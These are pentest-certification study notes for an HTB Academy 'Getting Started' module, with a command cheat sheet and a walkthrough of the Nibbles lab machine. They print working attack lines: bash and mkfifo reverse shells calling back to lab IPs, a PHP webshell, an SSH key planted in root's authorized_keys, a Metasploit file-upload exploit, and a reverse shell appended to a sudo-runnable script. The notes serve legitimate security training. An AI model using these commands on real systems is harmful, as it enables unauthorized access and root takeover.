---
title: "Getting Started"
description: "CPTS field notes for HTB Academy module 02, Getting Started: condensed concepts, exact commands and a cheat sheet."
---

## Overview
First hands-on module. Covers: infosec fundamentals (CIA triad, risk management, red/blue team), choosing/setting up a pentest distro (Parrot/Kali), staying organized (notes, tmux), connecting to HTB labs via OpenVPN, a crash course across the whole pentest lifecycle (scanning, web enum, public exploits, shells, privesc, file transfer), navigating the HTB platform, and a full guided walkthrough of the "Nibbles" machine as a first box. Ends with problem-solving tips (common pitfalls, how to ask for help).

## Key Concepts

- CIA triad: Confidentiality, Integrity, Availability -- the core goal of all infosec work.
- Risk management process (5 steps): Identify, Analyze, Evaluate, Deal with (accept/avoid/control/transfer), Monitor.
- Red team vs Blue team: Red = offense (pentesting, social engineering, red teaming). Blue = defense (policy, detection, response) -- the majority of infosec jobs.
- Pentest distro setup: Parrot Security OS (HTB's recommended distro) or Kali Linux; VM or dual-boot.
- Staying organized: take notes as you go (CherryTree, Obsidian, Notion, etc.), use tmux for session/pane management so you don't lose shells.
- VPN connectivity: HTB labs are reached via OpenVPN (.ovpn profile file) -- creates a tun0 interface routing you into the lab network.
- Typical workflow for "cracking a box": Scanning/Enumeration -> Web Footprinting (if applicable) -> Search for public exploits -> Gain a foothold (shell) -> Privilege Escalation -> Loot flags.
- Types of shells (detailed in Shells & Payloads module): reverse shell (target connects back to you) vs bind shell (you connect to a listener on target) vs web shell (PHP/ASP file dropped on a webserver).
- Common pitfalls: not reading tool output carefully, not enumerating thoroughly before jumping to exploitation, tunnel-visioning on one path, not taking notes, giving up too early instead of researching differently.
- Getting help effectively: state what you've already tried, what you know/don't know, be specific -- don't just say "it doesn't work" (ties back to Module 1's point on asking good questions).
- Nibbles walkthrough (first guided HTB machine) stages: Enumeration (nmap) -> Web Footprinting (find hidden /nibbleblog/ dir, identify CMS + version) -> Initial Foothold (authenticated file upload RCE in Nibbleblog) -> Privilege Escalation (sudo misconfig allowing a script run as root) -- also shown done via Metasploit as an alternate method.

### Engagement knowledge levels (recap, applied practically here)
Black-box (little/no info, heaviest recon burden) vs Grey-box (some info given, e.g. IP range/low-priv creds, less recon, more exploitation focus) vs White-box (full access/source/creds, deepest, most comprehensive). HTB's weekly "active" machines are approached black-box (IP + OS only given).

### Common ports to memorize cold (exam-relevant trivia)
| Port(s) | Service |
|---|---|
| 20/21 (TCP) | FTP |
| 22 (TCP) | SSH |
| 23 (TCP) | Telnet |
| 25 (TCP) | SMTP |
| 80 (TCP) | HTTP |
| 161 (TCP/UDP) | SNMP |
| 389 (TCP/UDP) | LDAP |
| 443 (TCP) | SSL/TLS (HTTPS) |
| 445 (TCP) | SMB |
| 3389 (TCP) | RDP |

### OWASP Top 10 (2021): know the categories
1. Broken Access Control
2. Cryptographic Failures
3. Injection
4. Insecure Design
5. Security Misconfiguration
6. Vulnerable and Outdated Components
7. Identification and Authentication Failures
8. Software and Data Integrity Failures
9. Security Logging and Monitoring Failures
10. Server-Side Request Forgery (SSRF)

### Shell types (recap table)
| Type | Communication method |
|---|---|
| Reverse shell | Target connects back to a listener on our box |
| Bind shell | Target listens; we connect to it |
| Web shell | Commands sent via HTTP params (GET/POST), output printed to the page: survives reboots, bypasses firewalls since it rides the existing web port, but not fully interactive |

Default webroots to check when dropping a webshell manually: Apache `/var/www/html/`, Nginx `/usr/local/nginx/html/`, IIS `C:\inetpub\wwwroot\`, XAMPP `C:\xampp\htdocs\`.

### TTY upgrade: fixing terminal size after the pty trick
After `python -c 'import pty; pty.spawn("/bin/bash")'` + background/stty/fg, the shell may not fill the terminal. Fix by checking your own terminal's values first (`echo $TERM`, `stty size` -> rows cols), then on the shell: `export TERM=xterm-256color` and `stty rows <N> columns <N>`.

### Staying organized: sample project folder structure
```
Projects/
└── Acme Company
    ├── EPT (External Pentest)
    │   ├── evidence/{credentials,data,screenshots}
    │   ├── logs
    │   ├── scans
    │   ├── scope
    │   └── tools
    └── IPT (Internal Pentest)
        └── ... (same subfolders)
```
Note-taking tool options: CherryTree, VS Code, Evernote, Notion, GitBook, Sublime Text, Notepad++. Maintain a personal cheat-sheet/knowledge base, a findings/vulnerability database (title, description, impact, remediation, references) to reuse across reports, and report templates per assessment type.

### VPN troubleshooting checklist (practical)
- Confirm `Initialization Sequence Completed` appeared after `sudo openvpn user.ovpn`.
- `ip -4 a show tun0`: confirms you have a VPN IP.
- `sudo netstat -rn`: confirms routing table has the lab network routed via tun0.
- `ping -c 4 <gateway-ip>`: confirms reachability.
- HTB VPN allows only **one device connected at a time**: a second simultaneous connection attempt fails.
- High latency? Switch to a geographically closer VPN server region (EU/US/AU/Singapore).
- Burp Suite gotcha: forgetting to turn the browser proxy back off after closing Burp silently breaks all browsing: check FoxyProxy/connection settings.
- SSH key/connectivity issues: regenerate with `ssh-keygen` (stored by default in `~/.ssh/`).

### Getting help effectively (recap, same principle as Module 1's "asking good questions")
State: what point you're stuck at (user/root), what steps you've already taken, what specifically is failing and what you tried to fix it. Never post spoilers for others; when answering others, give hints/direction, not full solutions.

## Tools & Commands
Full official module cheatsheet (HTB Academy "Getting Started" cheat sheet), reproduced for exam reference:

### Basic Tools -- General

```
sudo openvpn user.ovpn              # Connect to HTB lab VPN
ifconfig / ip a                     # Show our IP address
netstat -rn                         # Show networks reachable via the VPN
ssh user@10.10.10.10                # SSH to a remote server
ftp 10.129.42.253                   # FTP to a remote server
```

### tmux

```
tmux                                 # Start tmux
ctrl+b                               # default prefix key
prefix c                             # new window
prefix 1                             # switch to window N
prefix shift+%                       # split pane vertically
prefix shift+quote                   # split pane horizontally
prefix ->                            # switch to the pane on the right
```

### Vim

```
vim file                             # open file with vim
esc then i                           # enter INSERT mode
esc                                  # back to NORMAL mode
x / dw / dd                          # cut char / cut word / cut full line
yw / yy                              # copy word / copy full line
p                                     # paste
:N                                   # go to line N
:w                                   # write/save
:q!                                  # quit without saving
:wq                                  # write and quit
```

### Pentesting -- Service Scanning

```
nmap 10.129.42.253
nmap -sV -sC -p- 10.129.42.253
locate scripts/citrix                                         # list available nmap NSE scripts
nmap --script smb-os-discovery.nse -p445 10.10.10.40
netcat 10.10.10.10 22                                          # grab a service banner
smbclient -N -L 10.129.42.253                                  # list SMB shares (UNC path)
smbclient //10.129.42.253/users                                # connect to an SMB share
snmpwalk -v 2c -c public 10.129.42.253 1.3.6.1.2.1.1.5.0
onesixtyone -c dict.txt 10.129.42.254                           # brute force SNMP community string
```

### Pentesting -- Web Enumeration

```
gobuster dir -u http://10.10.10.121/ -w /usr/share/dirb/wordlists/common.txt
gobuster dns -d inlanefreight.com -w /usr/share/SecLists/Discovery/DNS/namelist.txt
curl -IL https://www.inlanefreight.com         # grab website banner/headers
whatweb 10.10.10.121                           # webserver/cert details
curl 10.10.10.121/robots.txt
ctrl+U                                         # view page source (Firefox)
```

### Pentesting -- Public Exploits

```
searchsploit openssh 7.2
msfconsole
search exploit eternalblue
use exploit/windows/smb/ms17_010_psexec
show options
set RHOSTS 10.10.10.40
check
exploit
```

### Pentesting -- Using Shells

```
nc -lvnp 1234                                                        # start a listener
bash -c 'bash -i >& /dev/tcp/10.10.10.10/1234 0>&1'                  # reverse shell (target side)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 1234 >/tmp/f   # reverse shell, mkfifo variant
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -lvp 1234 >/tmp/f       # bind shell (target side)
nc 10.10.10.1 1234                                                    # connect to a bind shell
python -c 'import pty; pty.spawn("/bin/bash")'                        # upgrade shell TTY (method 1)
# method 2: ctrl+z, then: stty raw -echo, then: fg + Enter (press Enter twice)
echo '<?php system($_GET["cmd"]);?>' > /var/www/html/shell.php        # drop a webshell
curl http://SERVER_IP:PORT/shell.php?cmd=id                           # use the webshell
```

### Pentesting -- Privilege Escalation

```
./linpeas.sh                                     # automated Linux privesc enumeration
sudo -l                                          # list current user's sudo privileges
sudo -u user /bin/echo Hello World!              # run a command as another user via sudo
sudo su -                                        # switch to root (if sudo access to su)
sudo su user -                                   # switch to another user (if sudo access to su)
ssh-keygen -f key                                # generate a new SSH keypair
echo "ssh-rsa AAAAB...SNIP...M= user@parrot" >> /root/.ssh/authorized_keys
ssh root@10.10.10.10 -i key                      # SSH in with the generated private key
```

### Pentesting -- Transferring Files

```
python3 -m http.server 8000                                  # quick local webserver
wget http://10.10.14.1:8000/linpeas.sh                        # download on target (wget)
curl http://10.10.14.1:8000/linenum.sh -o linenum.sh          # download on target (curl)
scp linenum.sh user@remotehost:/tmp/linenum.sh                # transfer via SCP (needs SSH access)
base64 shell -w 0                                             # encode a binary for safe copy/paste transfer
echo f0VMR...SNIP...InmDwU | base64 -d > shell                # decode it back on the other side
md5sum shell                                                  # verify the transferred file's integrity
```

## Enumeration
See dedicated modules: Network Enumeration with Nmap (03), Footprinting (04), Information Gathering - Web Edition (05).

## Exploitation / Technique Walkthrough
See Using the Metasploit Framework (09), Shells & Payloads (08). Full Nibbles box path, reproduced as exam-usable reference:

**Enumeration:**
```
nmap -sV --open -oA nibbles_initial_scan 10.129.42.190     # top 1000 ports, service version, open only
nmap -p- --open -oA nibbles_full_tcp_scan 10.129.42.190    # full TCP port range, catch non-standard ports
nmap -sC -p 22,80 -oA nibbles_script_scan 10.129.42.190    # default NSE scripts against found ports
nmap -sV --script=http-enum -oA nibbles_nmap_http_enum 10.129.42.190
```

**Web footprinting:**
```
whatweb 10.129.42.190                      # fingerprint web stack
curl http://10.129.42.190                  # view page source -> HTML comment reveals /nibbleblog/ dir
whatweb http://10.129.42.190/nibbleblog    # confirms Nibbleblog CMS
gobuster dir -u http://10.129.42.190/nibbleblog/ --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt
curl http://10.129.42.190/nibbleblog/README                               # confirms version v4.0.3 (known-vulnerable)
curl -s http://10.129.42.190/nibbleblog/content/private/users.xml | xmllint --format -   # confirms "admin" username + IP blacklist (brute-force protection active)
curl -s http://10.129.42.190/nibbleblog/content/private/config.xml | xmllint --format -  # site title/email hinted at password "nibbles" (= box name)
```
Credentials recovered: `admin:nibbles` (guessed from site/box naming clues, not cracked, a reminder to always consider all contextual info, same idea as using CeWL-generated wordlists from a target's own site).

**Initial foothold: manual path (admin portal "My Image" plugin abused for PHP upload):**
```php
<?php system('id'); ?>
```
Uploaded via the Plugins -> "My image" upload field (intended for images only, not validated) -> lands at `/nibbleblog/content/private/plugins/my_image/image.php` -> confirmed RCE via `curl http://10.129.42.190/nibbleblog/content/private/plugins/my_image/image.php`. Swapped payload for a reverse shell one-liner, caught with `nc -lvnp 9443`, then upgraded TTY with `python3 -c 'import pty; pty.spawn("/bin/bash")'` (note: `python` wasn't installed on this box, only `python3`).

**Initial foothold: Metasploit alternate path:**
```
msfconsole
search nibbleblog
use exploit/multi/http/nibbleblog_file_upload
set rhosts 10.129.42.190
set lhost 10.10.14.2
set username admin
set password nibbles
set targeturi nibbleblog
set payload generic/shell_reverse_tcp
exploit
```

## Privilege Escalation Notes
Found `personal.zip` in `/home/nibbler` containing `monitor.sh`, owned by `nibbler` and **world-writable**. `sudo -l` (after running LinEnum.sh) revealed:
```
(root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```
Since the script is writable by `nibbler` *and* runnable as root with no password, appending a reverse-shell one-liner to it and then running it with `sudo` yields a root shell:
```
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 8443 >/tmp/f' | tee -a monitor.sh
sudo /home/nibbler/personal/stuff/monitor.sh
```
Lesson: always append (never overwrite) a writable script you plan to abuse, and keep a backup copy first to avoid disruption. General technique covered in depth in Linux Privilege Escalation (25) / Windows Privilege Escalation (26).

## Cheat Sheet / Quick Reference
- VPN: `sudo openvpn <file>.ovpn`, check with `ip a` (look for tun0).
- First-box loop: `nmap -sV -sC -p- <ip>`, then enumerate found services/web dirs, then searchsploit / manual research, then get a shell, then sudo -l / linpeas.sh, then root.
- Always upgrade a raw netcat shell to a full TTY (python -c 'import pty; pty.spawn("/bin/bash")' then export TERM=xterm, stty raw -echo).

## Related HTB Machines / Labs
- Nibbles (Easy, Linux) -- the module's guided walkthrough machine (Nibbleblog file upload -> sudo misconfig privesc).

## Gotchas & Lessons Learned
- This module is a shallow pass across the whole path -- its value is the official cheatsheet above as a fast index, and the Nibbles walkthrough as a template for the overall workflow.
- Note-taking and tmux habits set up here are assumed/reused throughout every later module.
